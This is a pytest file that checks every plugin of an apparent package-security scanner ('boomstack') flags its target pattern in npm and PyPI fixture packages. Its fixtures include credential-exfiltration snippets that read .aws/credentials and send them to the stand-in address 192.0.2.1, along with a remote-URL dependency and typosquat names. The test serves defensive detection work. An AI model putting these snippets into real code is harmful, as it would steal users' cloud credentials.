"""Every built-in plugin finds something in every ecosystem it says it covers.

A plugin that names an ecosystem it was never tried in finds nothing there, and that reads as
"nothing wrong". Each case is a whole scan of a harmless package that has what the plugin looks for.
"""

import json
from collections.abc import Callable
from datetime import UTC, datetime

import pytest

from boomstack.plugins.registry import builtin_plugins
from boomstack.policy.engine import load_policy
from boomstack.scan import run_scan
from tests.conftest import REGISTRY, FakeFetcher, serve, serve_pypi
from tests.fixtures.build_fixtures import Member, build, make_tgz
from tests.fixtures.python_packages import METADATA, TARGET, WHEEL, WHEEL_NAME, wheel

NOW = datetime(2026, 12, 9, 12, 0, tzinfo=UTC)
BENIGN = "bs-fixture-benign"
MANIFEST = Member("package/package.json", b'{"name": "p", "version": "1.0.0"}')
STEALS = b"send(open('.aws/credentials')); fetch('https://192.0.2.1/')"
STEALS_IN_PYTHON = (
    "import requests\nrequests.post('https://192.0.2.1/', open('/x/.aws/credentials'))\n"
)


def from_npm(name: str, fixture: str, **entry) -> FakeFetcher:
    """``entry`` replaces fields of what the registry says about the version."""
    fetcher = serve(name, {"1.0.0": build(fixture)})
    address = f"{REGISTRY}/{name}"
    document = json.loads(fetcher.responses[address])
    document["time"] = {"created": "2026-12-08T12:00:00.000Z", "1.0.0": "2026-12-08T12:00:00.000Z"}
    document["versions"]["1.0.0"].update(entry)
    fetcher.responses[address] = json.dumps(document).encode()
    return fetcher


def without_the_record_of_the_one_before() -> FakeFetcher:
    fetcher = from_npm(BENIGN, BENIGN)
    address = f"{REGISTRY}/{BENIGN}"
    document = json.loads(fetcher.responses[address])
    recorded = {"dist": {"attestations": {"provenance": {"predicateType": "x"}}}}
    document["versions"]["0.9.0"] = {"name": BENIGN, "version": "0.9.0", **recorded}
    fetcher.responses[address] = json.dumps(document).encode()
    return fetcher


def from_pypi(name: str, data: bytes, **entry) -> FakeFetcher:
    return serve_pypi(name, {WHEEL_NAME.replace("demo", name): data}, **entry)


CASES: dict[tuple[str, str], tuple[str, Callable[[], FakeFetcher], str]] = {
    ("install-hooks", "npm"): (
        "bs-fixture-install-remote",
        lambda: from_npm("bs-fixture-install-remote", "bs-fixture-install-remote"),
        "hooks.remote_exec",
    ),
    ("install-hooks", "pypi"): (
        "demo",
        lambda: from_pypi("demo", wheel(files={"demo.pth": "import demo\n", "demo.py": ""})),
        "startup.runs_code",
    ),
    ("code-behaviour", "npm"): (
        "bs-fixture-obfuscated",
        lambda: from_npm("bs-fixture-obfuscated", "bs-fixture-obfuscated"),
        "obf.identifier_mangling",
    ),
    ("code-behaviour", "pypi"): (
        "demo",
        lambda: from_pypi("demo", wheel(files={"demo.py": "import os\nos.system('echo hi')\n"})),
        "exec.child_process",
    ),
    ("secret-exfiltration", "npm"): (
        "p",
        lambda: serve("p", {"1.0.0": make_tgz([MANIFEST, Member("package/index.js", STEALS)])}),
        "secrets.credentials",
    ),
    ("secret-exfiltration", "pypi"): (
        "demo",
        lambda: from_pypi("demo", wheel(files={"demo.py": STEALS_IN_PYTHON})),
        "secrets.credentials",
    ),
    ("manifest-integrity", "npm"): (
        BENIGN,
        lambda: from_npm(BENIGN, BENIGN, dependencies={"hidden": "^1.0.0"}),
        "manifest.dependencies_differ",
    ),
    ("manifest-integrity", "pypi"): (
        "demo",
        lambda: from_pypi("demo", WHEEL, **{"core-metadata": {"sha256": "0" * 64}}),
        "manifest.metadata_differs",
    ),
    ("dependency-risk", "npm"): (
        BENIGN,
        lambda: from_npm(BENIGN, BENIGN, dependencies={"x": "https://192.0.2.1/x.tgz"}),
        "deps.remote_address",
    ),
    ("dependency-risk", "pypi"): (
        "demo",
        lambda: from_pypi("demo", wheel(f"{METADATA}Requires-Dist: x @ https://192.0.2.1/x\n")),
        "deps.remote_address",
    ),
    ("provenance", "npm"): (
        BENIGN,
        lambda: without_the_record_of_the_one_before(),
        "provenance.missing",
    ),
    ("provenance", "pypi"): (
        "demo",
        lambda: serve_pypi(
            "demo",
            {WHEEL_NAME: WHEEL, WHEEL_NAME.replace("1.0", "0.9"): wheel(version="0.9")},
            each={WHEEL_NAME: {"provenance": None, "upload-time": "2026-02-01T00:00:00Z"}},
            **{
                "provenance": "https://pypi.org/integrity/x",
                "upload-time": "2026-01-01T00:00:00Z",
            },
        ),
        "provenance.missing",
    ),
    ("typosquat", "npm"): (
        "expresz",
        lambda: from_npm("expresz", BENIGN),
        "name.edit_distance",
    ),
    ("typosquat", "pypi"): (
        "requestz",
        lambda: from_pypi("requestz", WHEEL),
        "name.edit_distance",
    ),
    ("metadata-anomaly", "npm"): (
        BENIGN,
        lambda: from_npm(BENIGN, BENIGN),
        "meta.new_package",
    ),
    ("metadata-anomaly", "pypi"): (
        "demo",
        lambda: from_pypi("demo", WHEEL, **{"upload-time": "2026-12-08T12:00:00.000000Z"}),
        "meta.new_package",
    ),
}


def test_every_plugin_has_a_case_for_each_ecosystem_that_it_declares():
    declared = {(plugin.id, e) for plugin in builtin_plugins() for e in plugin.ecosystems}
    assert set(CASES) == declared


@pytest.mark.parametrize(("plugin", "ecosystem"), CASES, ids=[" ".join(case) for case in CASES])
def test_the_plugin_finds_what_it_looks_for(config, plugin, ecosystem):
    target, registry, signal = CASES[plugin, ecosystem]
    run = run_scan(
        target,
        config,
        load_policy(),
        "developer",
        package_manager="npm" if ecosystem == "npm" else "pip",
        python=TARGET,
        fetcher=registry(),
        now=NOW,
    )
    found = {f.signal_id: f for f in run.evaluation.plugin_run.findings if f.plugin_id == plugin}
    assert signal in found
    assert found[signal].evidence
